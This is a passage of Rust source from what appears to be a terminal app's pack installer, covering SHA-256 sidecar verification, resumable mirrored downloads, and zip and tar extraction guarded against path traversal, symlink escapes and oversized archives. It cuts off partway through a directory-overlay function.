                    detail: Some(if found.is_some() {
                        "Verified file".into()
                    } else {
                        "Missing file".into()
                    }),
                    path: found.as_ref().map(|p| normalize_path(p)),
                    active: Some(found.is_some()),
                });
            }
        }
    }

    items
}

fn resolve_pack_tool_bin(pack_dir: &Path, packs_bin_dir: &Path, command: &str) -> Option<PathBuf> {
    let candidates: Vec<String> = if cfg!(windows) {
        let lower = command.to_ascii_lowercase();
        if lower.ends_with(".exe") || lower.ends_with(".cmd") || lower.ends_with(".bat") {
            vec![command.to_string()]
        } else {
            vec![
                format!("{command}.exe"),
                format!("{command}.cmd"),
                format!("{command}.bat"),
                command.to_string(),
            ]
        }
    } else {
        vec![command.to_string()]
    };
    for name in &candidates {
        let in_pack = pack_dir.join("bin").join(name);
        if in_pack.is_file() {
            return Some(in_pack);
        }
        let in_shared = packs_bin_dir.join(name);
        if in_shared.is_file() {
            return Some(in_shared);
        }
    }
    crate::shell::on_path(command).map(PathBuf::from)
}

fn check_health(pack_dir: &Path, checks: &[String]) -> Vec<String> {
    let mut missing = Vec::new();
    for rel in checks {
        let exact = pack_dir.join(rel);
        let exists = exact.exists()
            || (cfg!(windows)
                && !rel.to_ascii_lowercase().ends_with(".exe")
                && pack_dir.join(format!("{rel}.exe")).exists());
        if !exists {
            missing.push(rel.clone());
        }
    }
    missing
}

// ---------------------------------------------------------------------------
// Mirror URL resolution, SHA-256 sidecar verification & resumable download
// ---------------------------------------------------------------------------

fn build_http_client() -> reqwest::Client {
    reqwest::Client::builder()
        .user_agent(format!("byndery/{}", env!("CARGO_PKG_VERSION")))
        .redirect(safe_redirect_policy())
        .connect_timeout(Duration::from_secs(15))
        .build()
        .unwrap_or_else(|_| reqwest::Client::new())
}

fn parse_sha256_sidecar(body: &str, expected_filename: &str) -> Result<String, String> {
    let first_line = body
        .lines()
        .map(str::trim)
        .find(|l| !l.is_empty() && !l.starts_with('#'))
        .ok_or_else(|| "Empty SHA-256 sidecar file.".to_string())?;
    let mut parts = first_line.split_whitespace();
    let digest = parts
        .next()
        .ok_or_else(|| "Missing SHA-256 digest in sidecar.".to_string())?;
    if !is_valid_sha256_hex(digest) {
        return Err(format!("Invalid SHA-256 digest in sidecar: {digest:?}"));
    }
    if let Some(file_col) = parts.next() {
        let cleaned = file_col.trim_start_matches('*');
        let fname = Path::new(cleaned)
            .file_name()
            .and_then(|n| n.to_str())
            .unwrap_or(cleaned);
        if !fname.eq_ignore_ascii_case(expected_filename) {
            return Err(format!(
                "SHA-256 sidecar filename mismatch: expected {expected_filename:?}, got {fname:?}"
            ));
        }
    }
    Ok(digest.to_ascii_lowercase())
}

fn is_official_github_sidecar_origin(url: &str) -> bool {
    let Ok(parsed) = url::Url::parse(url.trim()) else {
        return false;
    };
    let is_github = parsed.scheme() == "https"
        && parsed
            .host_str()
            .is_some_and(|h| h.eq_ignore_ascii_case("github.com"));
    #[cfg(test)]
    {
        is_github || is_test_loopback_http(&parsed)
    }
    #[cfg(not(test))]
    {
        is_github
    }
}

/// Resolves the mandatory 64-hex SHA-256 checksum for an artifact BEFORE downloading.
#[allow(dead_code)]
async fn resolve_expected_sha256(
    client: &reqwest::Client,
    manifest: &PackManifest,
    artifact: &PackArtifact,
    token: &AtomicBool,
) -> Result<String, String> {
    resolve_expected_sha256_with_mirror(client, manifest, artifact, "global", "", token).await
}

async fn fetch_sha256_sidecar(
    client: &reqwest::Client,
    sidecar_url: &str,
    filename: &str,
    timeout: Duration,
) -> Result<String, String> {
    let resp = tokio::time::timeout(timeout, client.get(sidecar_url).send())
        .await
        .map_err(|_| {
            format!("Timed out fetching SHA-256 sidecar for '{filename}' from {sidecar_url}")
        })?
        .map_err(|e| {
            format!("Failed to fetch SHA-256 sidecar for '{filename}' from {sidecar_url}: {e}")
        })?;

    if !resp.status().is_success() {
        return Err(format!(
            "Failed to fetch SHA-256 sidecar for '{filename}' (HTTP {}) — refusing unverified download.",
            resp.status()
        ));
    }

    let bytes = tokio::time::timeout(timeout, resp.bytes())
        .await
        .map_err(|_| format!("Timed out reading SHA-256 sidecar for '{filename}'"))?
        .map_err(|e| format!("Failed reading SHA-256 sidecar for '{filename}': {e}"))?;

    if bytes.len() > MAX_SIDECAR_BYTES {
        return Err(format!("SHA-256 sidecar for '{filename}' exceeds size limit."));
    }
    let text = std::str::from_utf8(&bytes)
        .map_err(|_| format!("SHA-256 sidecar for '{filename}' is not valid UTF-8."))?;
    parse_sha256_sidecar(text, filename)
}

/// Resolves the mandatory 64-hex SHA-256 checksum for an artifact BEFORE downloading.
///
/// - When `artifact.sha256` is pinned in the manifest, validates and uses it.
/// - When an official pack artifact has an empty `sha256` (e.g. `msys2-zsh` or
///   `zsh-powerlevel10k` release archives), requires a canonical GitHub `global`
///   URL and tries `{global_url}.sha256` first. When the active mirror is `china`
///   or `custom` and `github.com` is unreachable, falls back to the mirror's
///   `.sha256` sidecar (still enforcing HTTPS + strict 64-hex + filename validation).
/// - Custom packs with empty `sha256` are always rejected.
async fn resolve_expected_sha256_with_mirror(
    client: &reqwest::Client,
    manifest: &PackManifest,
    artifact: &PackArtifact,
    mirror_preset: &str,
    custom_mirror: &str,
    token: &AtomicBool,
) -> Result<String, String> {
    check_cancelled(token)?;
    if !artifact.sha256.is_empty() {
        if !is_valid_sha256_hex(&artifact.sha256) {
            return Err(format!(
                "Invalid SHA-256 digest for {}: {:?}",
                artifact.filename, artifact.sha256
            ));
        }
        return Ok(artifact.sha256.to_ascii_lowercase());
    }

    if !manifest.official {
        return Err(format!(
            "Refusing to install custom pack artifact '{}' without a SHA-256 digest.",
            artifact.filename
        ));
    }

    let global_url = artifact.urls.get("global").ok_or_else(|| {
        format!(
            "Cannot verify SHA-256 for official artifact '{}': missing canonical global URL.",
            artifact.filename
        )
    })?;
    if !is_official_github_sidecar_origin(global_url) {
        return Err(format!(
            "Refusing to fetch SHA-256 sidecar from non-GitHub origin for '{}'.",
            artifact.filename
        ));
    }

    let canonical_sidecar = format!("{global_url}.sha256");
    let has_mirror_fallback =
        mirror_preset.eq_ignore_ascii_case("china") || mirror_preset.eq_ignore_ascii_case("custom");
    let primary_timeout = if has_mirror_fallback {
        Duration::from_secs(6)
    } else {
        Duration::from_secs(15)
    };

    match fetch_sha256_sidecar(client, &canonical_sidecar, &artifact.filename, primary_timeout).await {
        Ok(digest) => Ok(digest),
        Err(primary_err) => {
            if !has_mirror_fallback {
                return Err(primary_err);
            }
            // Fall back to the configured mirror's `.sha256` sidecar when github.com is blocked/unreachable.
            let mirror_urls = candidate_urls(artifact, mirror_preset, custom_mirror);
            for mirror_url in mirror_urls {
                check_cancelled(token)?;
                if mirror_url == *global_url || !is_allowed_artifact_url(&mirror_url) {
                    continue;
                }
                let sidecar = format!("{mirror_url}.sha256");
                if let Ok(digest) =
                    fetch_sha256_sidecar(client, &sidecar, &artifact.filename, Duration::from_secs(12))
                        .await
                {
                    return Ok(digest);
                }
            }
            Err(primary_err)
        }
    }
}

fn candidate_urls(artifact: &PackArtifact, mirror_preset: &str, custom_mirror: &str) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    let mut push_unique = |u: String| {
        if !u.is_empty() && !out.contains(&u) {
            out.push(u);
        }
    };

    if mirror_preset == "custom" {
        if let Some(u) = artifact.urls.get("custom") {
            push_unique(u.clone());
        } else {
            let cm = custom_mirror.trim();
            if is_allowed_artifact_url(cm) {
                if let Some(global) = artifact.urls.get("global").or_else(|| artifact.urls.values().next()) {
                    let built = if cm.contains("{url}") {
                        cm.replace("{url}", global)
                    } else if cm.contains("{filename}") {
                        cm.replace("{filename}", &artifact.filename)
                    } else if cm.ends_with('/') {
                        format!("{cm}{global}")
                    } else {
                        format!("{cm}/{global}")
                    };
                    push_unique(built);
                }
            }
        }
    }

    if let Some(u) = artifact.urls.get(mirror_preset) {
        push_unique(u.clone());
    }
    if let Some(u) = artifact.urls.get("global") {
        push_unique(u.clone());
    }
    for u in artifact.urls.values() {
        push_unique(u.clone());
    }
    out
}

fn check_cancelled(token: &AtomicBool) -> Result<(), String> {
    if token.load(Ordering::SeqCst) {
        Err("Installation cancelled.".into())
    } else {
        Ok(())
    }
}

#[allow(clippy::too_many_arguments)]
async fn download_artifact_resumable(
    client: &reqwest::Client,
    dl_dir: &Path,
    artifact: &PackArtifact,
    expected_sha256: &str,
    urls: &[String],
    token: &Arc<AtomicBool>,
    bytes_before: u64,
    total_bytes: u64,
    artifact_index: usize,
    artifact_count: usize,
    on_progress: &Arc<dyn Fn(PackProgressEvent) + Send + Sync + 'static>,
    pack_id: &str,
) -> Result<PathBuf, String> {
    let expected = expected_sha256.trim().to_ascii_lowercase();
    if !is_valid_sha256_hex(&expected) {
        return Err(format!(
            "Refusing to download '{}' without a valid SHA-256 digest.",
            artifact.filename
        ));
    }

    let final_path = dl_dir.join(&artifact.filename);
    let part_path = dl_dir.join(format!("{}.part", artifact.filename));

    // Reuse an already-downloaded archive ONLY after verifying its SHA-256 matches `expected`.
    if tokio::fs::try_exists(&final_path).await.unwrap_or(false) {
        if sha256_file_async(&final_path, token).await? == expected {
            return Ok(final_path);
        }
        let _ = tokio::fs::remove_file(&final_path).await;
    }

    let mut last_err = String::from("Download failed");

    for url in urls {
        check_cancelled(token)?;

        // Check if existing `.part` file is already complete and valid.
        let mut existing_len = tokio::fs::metadata(&part_path).await.map(|m| m.len()).unwrap_or(0);
        if existing_len > 0 && artifact.size > 0 && existing_len == artifact.size {
            let verify_total = bytes_before + existing_len;
            let verify_frac = if total_bytes > 0 {
                (verify_total as f64 / total_bytes as f64).clamp(0.0, 1.0)
            } else {
                ((artifact_index + 1) as f64 / artifact_count.max(1) as f64).clamp(0.0, 1.0)
            };
            on_progress(PackProgressEvent {
                pack_id: pack_id.into(),
                stage: PackStage::Verifying,
                fraction: verify_frac,
                bytes_downloaded: Some(verify_total),
                bytes_total: (total_bytes > 0).then_some(total_bytes),
                message: Some(format!("Verifying {}...", artifact.filename)),
            });
            if sha256_file_async(&part_path, token).await? == expected {
                tokio::fs::rename(&part_path, &final_path).await.map_err(|e| e.to_string())?;
                return Ok(final_path);
            }
            let _ = tokio::fs::remove_file(&part_path).await;
            existing_len = 0;
        } else if artifact.size > 0 && existing_len > artifact.size {
            let _ = tokio::fs::remove_file(&part_path).await;
            existing_len = 0;
        }

        let mut req = client.get(url);
        if existing_len > 0 {
            req = req.header(reqwest::header::RANGE, format!("bytes={existing_len}-"));
        }

        let mut resp = match req.send().await {
            Ok(r) => r,
            Err(e) => {
                last_err = format!("Failed to reach {url}: {e}");
                continue;
            }
        };

        // Handle 416 Range Not Satisfiable by restarting from byte 0.
        if resp.status() == reqwest::StatusCode::RANGE_NOT_SATISFIABLE {
            let _ = tokio::fs::remove_file(&part_path).await;
            existing_len = 0;
            resp = match client.get(url).send().await {
                Ok(r) => r,
                Err(e) => {
                    last_err = format!("Failed to reach {url}: {e}");
                    continue;
                }
            };
        }

        if !resp.status().is_success() {
            last_err = format!("HTTP {} downloading {}", resp.status(), artifact.filename);
            continue;
        }

        let (mut file, mut downloaded) = if resp.status() == reqwest::StatusCode::PARTIAL_CONTENT && existing_len > 0 {
            let f = tokio::fs::OpenOptions::new()
                .create(true)
                .append(true)
                .open(&part_path)
                .await
                .map_err(|e| e.to_string())?;
            (f, existing_len)
        } else {
            let f = tokio::fs::File::create(&part_path).await.map_err(|e| e.to_string())?;
            (f, 0u64)
        };

        let expected_artifact_total = if resp.status() == reqwest::StatusCode::PARTIAL_CONTENT {
            resp.content_length().map(|rem| rem + downloaded).unwrap_or(artifact.size)
        } else {
            resp.content_length().unwrap_or(artifact.size)
        };
        let overall_total = if total_bytes > 0 {
            total_bytes.max(bytes_before + expected_artifact_total)
        } else {
            bytes_before + expected_artifact_total
        };

        let mut stream = resp.bytes_stream();
        let mut last_emit = Instant::now() - Duration::from_secs(1);
        let mut stream_ok = true;

        while let Some(chunk_res) = stream.next().await {
            if token.load(Ordering::SeqCst) {
                let _ = file.flush().await;
                return Err("Installation cancelled.".into());
            }
            let chunk = match chunk_res {
                Ok(c) => c,
                Err(e) => {
                    last_err = format!("Download interrupted for {}: {e}", artifact.filename);
                    stream_ok = false;
                    break;
                }
            };
            file.write_all(&chunk).await.map_err(|e| e.to_string())?;
            downloaded += chunk.len() as u64;

            if last_emit.elapsed() >= Duration::from_millis(80) {
                last_emit = Instant::now();
                let current_total = bytes_before + downloaded;
                let frac = if overall_total > 0 {
                    current_total as f64 / overall_total as f64
                } else {
                    artifact_index as f64 / artifact_count.max(1) as f64
                };
                on_progress(PackProgressEvent {
                    pack_id: pack_id.into(),
                    stage: PackStage::Downloading,
                    fraction: frac.clamp(0.0, 0.99),
                    bytes_downloaded: Some(current_total),
                    bytes_total: (overall_total > 0).then_some(overall_total),
                    message: Some(format!("Downloading {} ({}/{})", artifact.filename, artifact_index + 1, artifact_count)),
                });
            }
        }

        file.flush().await.map_err(|e| e.to_string())?;
        drop(file);

        if !stream_ok {
            continue;
        }

        // Emit final download tick for this artifact.
        let current_total = bytes_before + downloaded;
        let frac = if overall_total > 0 {
            current_total as f64 / overall_total as f64
        } else {
            (artifact_index + 1) as f64 / artifact_count.max(1) as f64
        };
        on_progress(PackProgressEvent {
            pack_id: pack_id.into(),
            stage: PackStage::Downloading,
            fraction: frac.clamp(0.0, 1.0),
            bytes_downloaded: Some(current_total),
            bytes_total: (overall_total > 0).then_some(overall_total),
            message: Some(format!("Downloaded {}", artifact.filename)),
        });

        // Always verify SHA-256 digest before accepting the downloaded archive.
        // Keep progress fraction monotonic instead of jumping backward to 50%.
        on_progress(PackProgressEvent {
            pack_id: pack_id.into(),
            stage: PackStage::Verifying,
            fraction: frac.clamp(0.0, 1.0),
            bytes_downloaded: Some(current_total),
            bytes_total: (overall_total > 0).then_some(overall_total),
            message: Some(format!("Verifying SHA-256 for {}...", artifact.filename)),
        });
        let actual = sha256_file_async(&part_path, token).await?;
        if actual != expected {
            let _ = tokio::fs::remove_file(&part_path).await;
            last_err = format!(
                "SHA-256 checksum mismatch for {} (expected {}, got {})",
                artifact.filename, expected, actual
            );
            continue;
        }
        on_progress(PackProgressEvent {
            pack_id: pack_id.into(),
            stage: PackStage::Verifying,
            fraction: frac.clamp(0.0, 1.0),
            bytes_downloaded: Some(current_total),
            bytes_total: (overall_total > 0).then_some(overall_total),
            message: Some(format!("Verified {}", artifact.filename)),
        });

        tokio::fs::rename(&part_path, &final_path).await.map_err(|e| e.to_string())?;
        return Ok(final_path);
    }

    Err(last_err)
}

async fn sha256_file_async(path: &Path, token: &AtomicBool) -> Result<String, String> {
    let mut f = tokio::fs::File::open(path).await.map_err(|e| e.to_string())?;
    let mut hasher = Sha256::new();
    // Heap-allocate the read buffer so nested pack install/repair futures stay
    // tiny on Windows' 1 MB UI/IPC thread stack (avoids 0xc00000fd overflow).
    let mut buf = vec![0u8; 64 * 1024];
    loop {
        check_cancelled(token)?;
        let n = f.read(&mut buf).await.map_err(|e| e.to_string())?;
        if n == 0 {
            break;
        }
        hasher.update(&buf[..n]);
    }
    Ok(hex::encode(hasher.finalize()))
}

// ---------------------------------------------------------------------------
// Safe archive extraction (tar.zst, tar.gz, zip, raw)
// ---------------------------------------------------------------------------

fn copy_bounded<R: Read, W: std::io::Write>(
    reader: &mut R,
    writer: &mut W,
    total_bytes: &mut u64,
    max_bytes: u64,
    token: &AtomicBool,
) -> Result<u64, String> {
    let mut buf = vec![0u8; 64 * 1024];
    let mut written = 0u64;
    loop {
        check_cancelled(token)?;
        let n = reader.read(&mut buf).map_err(|e| e.to_string())?;
        if n == 0 {
            break;
        }
        let next_total = total_bytes
            .checked_add(n as u64)
            .ok_or_else(|| "Archive uncompressed size overflow.".to_string())?;
        if next_total > max_bytes {
            return Err(format!(
                "Archive exceeds maximum uncompressed size limit ({max_bytes} bytes)."
            ));
        }
        *total_bytes = next_total;
        writer.write_all(&buf[..n]).map_err(|e| e.to_string())?;
        written += n as u64;
    }
    Ok(written)
}

fn extract_tar_stream<R: Read>(
    reader: R,
    dest: &Path,
    token: &AtomicBool,
    on_progress: &dyn Fn(f64),
) -> Result<(), String> {
    extract_tar_stream_with_limits(
        reader,
        dest,
        token,
        on_progress,
        MAX_EXTRACT_BYTES,
        MAX_EXTRACT_ENTRIES,
    )
}

fn extract_tar_stream_with_limits<R: Read>(
    reader: R,
    dest: &Path,
    token: &AtomicBool,
    on_progress: &dyn Fn(f64),
    max_bytes: u64,
    max_entries: u64,
) -> Result<(), String> {
    let mut archive = tar::Archive::new(reader);
    archive.set_preserve_permissions(false);
    let mut count = 0u64;
    let mut total_bytes = 0u64;
    let mut created_symlinks: Vec<(PathBuf, String)> = Vec::new();

    for entry_res in archive.entries().map_err(|e| e.to_string())? {
        check_cancelled(token)?;
        let mut entry = entry_res.map_err(|e| e.to_string())?;
        let raw_path = entry.path().map_err(|e| e.to_string())?.to_string_lossy().into_owned();
        // Skip archive root entry (`.` or `./`).
        if raw_path == "." || raw_path == "./" {
            continue;
        }
        count += 1;
        if count > max_entries {
            return Err(format!(
                "Archive exceeds maximum entry count ({max_entries})."
            ));
        }
        let rel = sanitize_rel_path(&raw_path)?;
        ensure_no_symlink_ancestors(dest, &rel)?;
        let target = dest.join(&rel);
        let kind = entry.header().entry_type();

        if kind.is_dir() {
            if std::fs::symlink_metadata(&target).is_ok_and(|m| m.file_type().is_symlink()) {
                return Err(format!("Refusing to overwrite symlink with directory: {}", rel.display()));
            }
            std::fs::create_dir_all(&target).map_err(|e| format!("{}: {e}", rel.display()))?;
        } else if kind.is_file() {
            let declared = entry.header().size().unwrap_or(0);
            if total_bytes.saturating_add(declared) > max_bytes {
                return Err(format!(
                    "Archive exceeds maximum uncompressed size limit ({max_bytes} bytes)."
                ));
            }
            if let Some(parent) = target.parent() {
                std::fs::create_dir_all(parent).map_err(|e| format!("{}: {e}", rel.display()))?;
            }
            remove_if_file(&target);
            let mut out = std::fs::File::create(&target).map_err(|e| format!("{}: {e}", rel.display()))?;
            copy_bounded(&mut entry, &mut out, &mut total_bytes, max_bytes, token)
                .map_err(|e| format!("{}: {e}", rel.display()))?;
            #[cfg(unix)]
            if let Ok(mode) = entry.header().mode() {
                use std::os::unix::fs::PermissionsExt;
                let safe_mode = (mode & 0o777) | 0o600;
                let _ = std::fs::set_permissions(&target, std::fs::Permissions::from_mode(safe_mode));
            }
        } else if kind.is_hard_link() {
            let link_raw = entry
                .link_name()
                .map_err(|e| e.to_string())?
                .ok_or_else(|| format!("Hard link missing target: {}", rel.display()))?
                .to_string_lossy()
                .into_owned();
            let link_rel = sanitize_rel_path(&link_raw)?;
            ensure_no_symlink_ancestors(dest, &link_rel)?;
            let link_src = dest.join(&link_rel);
            if std::fs::symlink_metadata(&link_src).is_ok_and(|m| m.file_type().is_symlink()) {
                return Err(format!("Refusing hard link to symlink: {}", rel.display()));
            }
            if let Some(parent) = target.parent() {
                std::fs::create_dir_all(parent).map_err(|e| format!("{}: {e}", rel.display()))?;
            }
            remove_if_file(&target);
            if std::fs::hard_link(&link_src, &target).is_err() {
                std::fs::copy(&link_src, &target).map_err(|e| format!("{}: {e}", rel.display()))?;
            }
        } else if kind.is_symlink() {
            let link_raw = entry
                .link_name()
                .map_err(|e| e.to_string())?
                .ok_or_else(|| format!("Symlink missing target: {}", rel.display()))?
                .to_string_lossy()
                .into_owned();
            let safe_target = validate_symlink_target(dest, &rel, &link_raw)?;
            if let Some(parent) = target.parent() {
                std::fs::create_dir_all(parent).map_err(|e| format!("{}: {e}", rel.display()))?;
            }
            remove_if_file(&target);
            create_safe_symlink(&safe_target, &target)?;
            created_symlinks.push((rel, link_raw));
        } else {
            // Skip PAX headers and reject special device/FIFO entries.
            if !matches!(
                kind,
                tar::EntryType::XHeader | tar::EntryType::XGlobalHeader | tar::EntryType::GNULongName | tar::EntryType::GNULongLink
            ) {
                return Err(format!("Unsupported tar entry type {:?} for {}", kind, rel.display()));
            }
        }

        if count.is_multiple_of(250) {
            on_progress((1.0 - 1.0 / (1.0 + count as f64 / 2000.0)).min(0.95));
        }
    }

    // Second-pass validation catches reverse-order symlink chains where a symlink
    // pointed at a target name that was later created as another symlink.
    for (rel, link_raw) in &created_symlinks {
        validate_symlink_target(dest, rel, link_raw)?;
    }

    on_progress(1.0);
    Ok(())
}

pub fn extract_tar_zst(archive_path: &Path, dest: &Path, token: &AtomicBool, on_progress: &dyn Fn(f64)) -> Result<(), String> {
    let file = std::fs::File::open(archive_path).map_err(|e| e.to_string())?;
    let decoder = zstd::stream::read::Decoder::new(file).map_err(|e| e.to_string())?;
    extract_tar_stream(decoder, dest, token, on_progress)
}

pub fn extract_tar_gz(archive_path: &Path, dest: &Path, token: &AtomicBool, on_progress: &dyn Fn(f64)) -> Result<(), String> {
    let file = std::fs::File::open(archive_path).map_err(|e| e.to_string())?;
    let decoder = flate2::read::GzDecoder::new(file);
    extract_tar_stream(decoder, dest, token, on_progress)
}

pub fn extract_zip(archive_path: &Path, dest: &Path, token: &AtomicBool, on_progress: &dyn Fn(f64)) -> Result<(), String> {
    extract_zip_with_limits(
        archive_path,
        dest,
        token,
        on_progress,
        MAX_EXTRACT_BYTES,
        MAX_EXTRACT_ENTRIES,
    )
}

fn extract_zip_with_limits(
    archive_path: &Path,
    dest: &Path,
    token: &AtomicBool,
    on_progress: &dyn Fn(f64),
    max_bytes: u64,
    max_entries: u64,
) -> Result<(), String> {
    let file = std::fs::File::open(archive_path).map_err(|e| e.to_string())?;
    let mut zip = zip::ZipArchive::new(file).map_err(|e| format!("Invalid zip archive: {e}"))?;
    if zip.len() as u64 > max_entries {
        return Err(format!(
            "Archive exceeds maximum entry count ({max_entries})."
        ));
    }
    let total = zip.len().max(1);
    let mut total_bytes = 0u64;
    let mut created_symlinks: Vec<(PathBuf, String)> = Vec::new();

    for i in 0..zip.len() {
        check_cancelled(token)?;
        let mut entry = zip.by_index(i).map_err(|e| e.to_string())?;
        let raw_name = entry.name().map_err(|e| e.to_string())?.into_owned();
        if raw_name.is_empty() || raw_name == "." || raw_name == "./" {
            continue;
        }
        // Defense in depth: require both zip::enclosed_name() AND our strict sanitizer.
        if entry.enclosed_name().is_none() {
            return Err(format!("Unsafe zip path rejected: {raw_name}"));
        }
        let rel = sanitize_rel_path(&raw_name)?;
        ensure_no_symlink_ancestors(dest, &rel)?;
        let target = dest.join(&rel);

        if entry.is_symlink() {
            let mut link_target = String::new();
            (&mut entry)
                .take(4097)
                .read_to_string(&mut link_target)
                .map_err(|e| format!("Failed reading zip symlink target: {e}"))?;
            if link_target.len() > 4096 {
                return Err(format!("Zip symlink target too long: {}", rel.display()));
            }
            let trimmed = link_target.trim().to_string();
            let safe_target = validate_symlink_target(dest, &rel, &trimmed)?;
            if let Some(parent) = target.parent() {
                std::fs::create_dir_all(parent).map_err(|e| format!("{}: {e}", rel.display()))?;
            }
            remove_if_file(&target);
            create_safe_symlink(&safe_target, &target)?;
            created_symlinks.push((rel, trimmed));
        } else if entry.is_dir() {
            if std::fs::symlink_metadata(&target).is_ok_and(|m| m.file_type().is_symlink()) {
                return Err(format!("Refusing to overwrite symlink with directory: {}", rel.display()));
            }
            std::fs::create_dir_all(&target).map_err(|e| format!("{}: {e}", rel.display()))?;
        } else {
            if total_bytes.saturating_add(entry.size()) > max_bytes {
                return Err(format!(
                    "Archive exceeds maximum uncompressed size limit ({max_bytes} bytes)."
                ));
            }
            if let Some(parent) = target.parent() {
                std::fs::create_dir_all(parent).map_err(|e| format!("{}: {e}", rel.display()))?;
            }
            remove_if_file(&target);
            let mut out = std::fs::File::create(&target).map_err(|e| format!("{}: {e}", rel.display()))?;
            copy_bounded(&mut entry, &mut out, &mut total_bytes, max_bytes, token)
                .map_err(|e| format!("{}: {e}", rel.display()))?;
            #[cfg(unix)]
            if let Some(mode) = entry.unix_mode() {
                use std::os::unix::fs::PermissionsExt;
                let safe_mode = (mode & 0o777) | 0o600;
                let _ = std::fs::set_permissions(&target, std::fs::Permissions::from_mode(safe_mode));
            }
        }

        if (i + 1) % 25 == 0 || i + 1 == total {
            on_progress(((i + 1) as f64 / total as f64).min(1.0));
        }
    }

    for (rel, link_raw) in &created_symlinks {
        validate_symlink_target(dest, rel, link_raw)?;
    }

    Ok(())
}

pub fn extract_raw(src_path: &Path, dest: &Path, filename: &str, executable: bool, token: &AtomicBool) -> Result<(), String> {
    check_cancelled(token)?;
    validate_single_name(filename, "raw artifact filename")?;
    let meta = std::fs::metadata(src_path).map_err(|e| e.to_string())?;
    if meta.len() > MAX_EXTRACT_BYTES {
        return Err(format!(
            "Raw artifact exceeds maximum size limit ({MAX_EXTRACT_BYTES} bytes)."
        ));
    }
    std::fs::create_dir_all(dest).map_err(|e| e.to_string())?;
    let target = dest.join(filename);
    remove_if_file(&target);
    std::fs::copy(src_path, &target).map_err(|e| e.to_string())?;
    #[cfg(unix)]
    if executable {
        use std::os::unix::fs::PermissionsExt;
        let _ = std::fs::set_permissions(&target, std::fs::Permissions::from_mode(0o755));
    }
    #[cfg(not(unix))]
    let _ = executable;
    Ok(())
}

fn create_safe_symlink(target: &Path, link: &Path) -> Result<(), String> {
    #[cfg(unix)]
    {
        std::os::unix::fs::symlink(target, link).map_err(|e| e.to_string())
    }
    #[cfg(windows)]
    {
        // On Windows without Developer Mode, symlinks can fail with ERROR_PRIVILEGE_NOT_HELD.
        // Try symlink first; fall back to copying if the target already exists in staging.
        if std::os::windows::fs::symlink_file(target, link).is_ok() {
            return Ok(());
        }
        let resolved = link.parent().unwrap_or_else(|| Path::new(".")).join(target);
        if resolved.is_file() {
            std::fs::copy(&resolved, link).map(|_| ()).map_err(|e| e.to_string())
        } else {
            Err(format!("Could not create symlink {} -> {}", link.display(), target.display()))
        }
    }
}

fn clear_readonly(path: &Path) {
    if let Ok(meta) = std::fs::symlink_metadata(path) {
        if !meta.is_dir() {
            let mut perm = meta.permissions();
            #[allow(clippy::permissions_set_readonly_false)]
            perm.set_readonly(false);
            let _ = std::fs::set_permissions(path, perm);
        }
    }
}

fn remove_if_file(path: &Path) {
    if let Ok(meta) = std::fs::symlink_metadata(path) {
        if !meta.is_dir() {
            clear_readonly(path);
            let _ = std::fs::remove_file(path);
        }
    }
}

// ---------------------------------------------------------------------------
// Atomic swap, overlay repair, bin linking, and cleanup
// ---------------------------------------------------------------------------

fn atomic_swap_dir(staging: &Path, dest: &Path, id: &str) -> Result<(), String> {
    if let Some(parent) = dest.parent() {
        std::fs::create_dir_all(parent).map_err(|e| e.to_string())?;
    }
    let backup = if dest.exists() {
        let b = dest
            .parent()
            .unwrap_or_else(|| Path::new("."))
            .join(format!(".backup-{id}-{}", uuid::Uuid::new_v4()));
        std::fs::rename(dest, &b).map_err(|e| {
            format!("Could not replace existing pack directory '{}' (close terminals using it and retry): {e}", dest.display())
        })?;
        Some(b)
    } else {
        None
    };

    match std::fs::rename(staging, dest) {
        Ok(()) => {
            if let Some(b) = backup {
                let _ = std::fs::remove_dir_all(b);
            }
            Ok(())
        }
        Err(e) => {
            if let Some(b) = backup {
                let _ = std::fs::rename(b, dest);
            }
            Err(format!("Could not finalize pack installation: {e}"))
        }
    }
}

/// Recursively overlays `src` onto `dst`, overwriting base files (clearing
/// read-only flags first) while preserving any extra files already in `dst`.
/// Refuses to follow or traverse any symlink pointing outside `dst`.
pub fn overlay_dir(src: &Path, dst: &Path) -> Result<(), String> {
    if std::fs::symlink_metadata(dst).is_ok_and(|m| m.file_type().is_symlink()) {
        return Err(format!(
            "Refusing to overlay into symlink destination: {}",
            dst.display()
        ));
    }
    std::fs::create_dir_all(dst).map_err(|e| e.to_string())?;
    let canon_dst_root = std::fs::canonicalize(dst).map_err(|e| e.to_string())?;
    overlay_dir_rooted(src, dst, dst, &canon_dst_root)
}

fn overlay_dir_rooted(
    src: &Path,
    dst: &Path,
    dst_root: &Path,
    canon_dst_root: &Path,
) -> Result<(), String> {
    if std::fs::symlink_metadata(dst).is_ok_and(|m| m.file_type().is_symlink()) {
        return Err(format!(
            "Refusing to traverse symlink directory during overlay: {}",
            dst.display()
        ));
    }
    std::fs::create_dir_all(dst).map_err(|e| e.to_string())?;
    let canon_dst = std::fs::canonicalize(dst).map_err(|e| e.to_string())?;
    if !canon_dst.starts_with(canon_dst_root) {
        return Err(format!(
            "Overlay destination escaped pack directory: {}",
            dst.display()
        ));
    }

    for entry in std::fs::read_dir(src).map_err(|e| e.to_string())? {
        let entry = entry.map_err(|e| e.to_string())?;
        let from = entry.path();
        let to = dst.join(entry.file_name());
        let src_meta = std::fs::symlink_metadata(&from).map_err(|e| e.to_string())?;
        let src_ft = src_meta.file_type();

        if src_ft.is_dir() {
            if std::fs::symlink_metadata(&to).is_ok_and(|m| m.file_type().is_symlink()) {
                return Err(format!(
                    "Refusing to descend into symlink directory in destination: {}",
                    to.display()
                ));
            }
            overlay_dir_rooted(&from, &to, dst_root, canon_dst_root)?;
        } else if src_ft.is_symlink() {
            let target = std::fs::read_link(&from).map_err(|e| e.to_string())?;
            let rel = to.strip_prefix(dst_root).unwrap_or(to.as_path());
            validate_symlink_target(dst_root, rel, &target.to_string_lossy())?;
            if let Ok(to_meta) = std::fs::symlink_metadata(&to) {
                if to_meta.file_type().is_symlink()
                    && !std::fs::canonicalize(&to)
                        .is_ok_and(|c| c.starts_with(canon_dst_root))
                {
                    return Err(format!(
                        "Refusing to replace escaping symlink at {}",
                        to.display()
                    ));
                }
            }
            remove_if_file(&to);
            create_safe_symlink(&target, &to)?;
        } else {
            if let Ok(to_meta) = std::fs::symlink_metadata(&to) {
                if to_meta.file_type().is_symlink()
                    && !std::fs::canonicalize(&to)
                        .is_ok_and(|c| c.starts_with(canon_dst_root))
                {
                    return Err(format!(
                        "Refusing to write over escaping symlink at {}",
                        to.display()
                    ));
                }
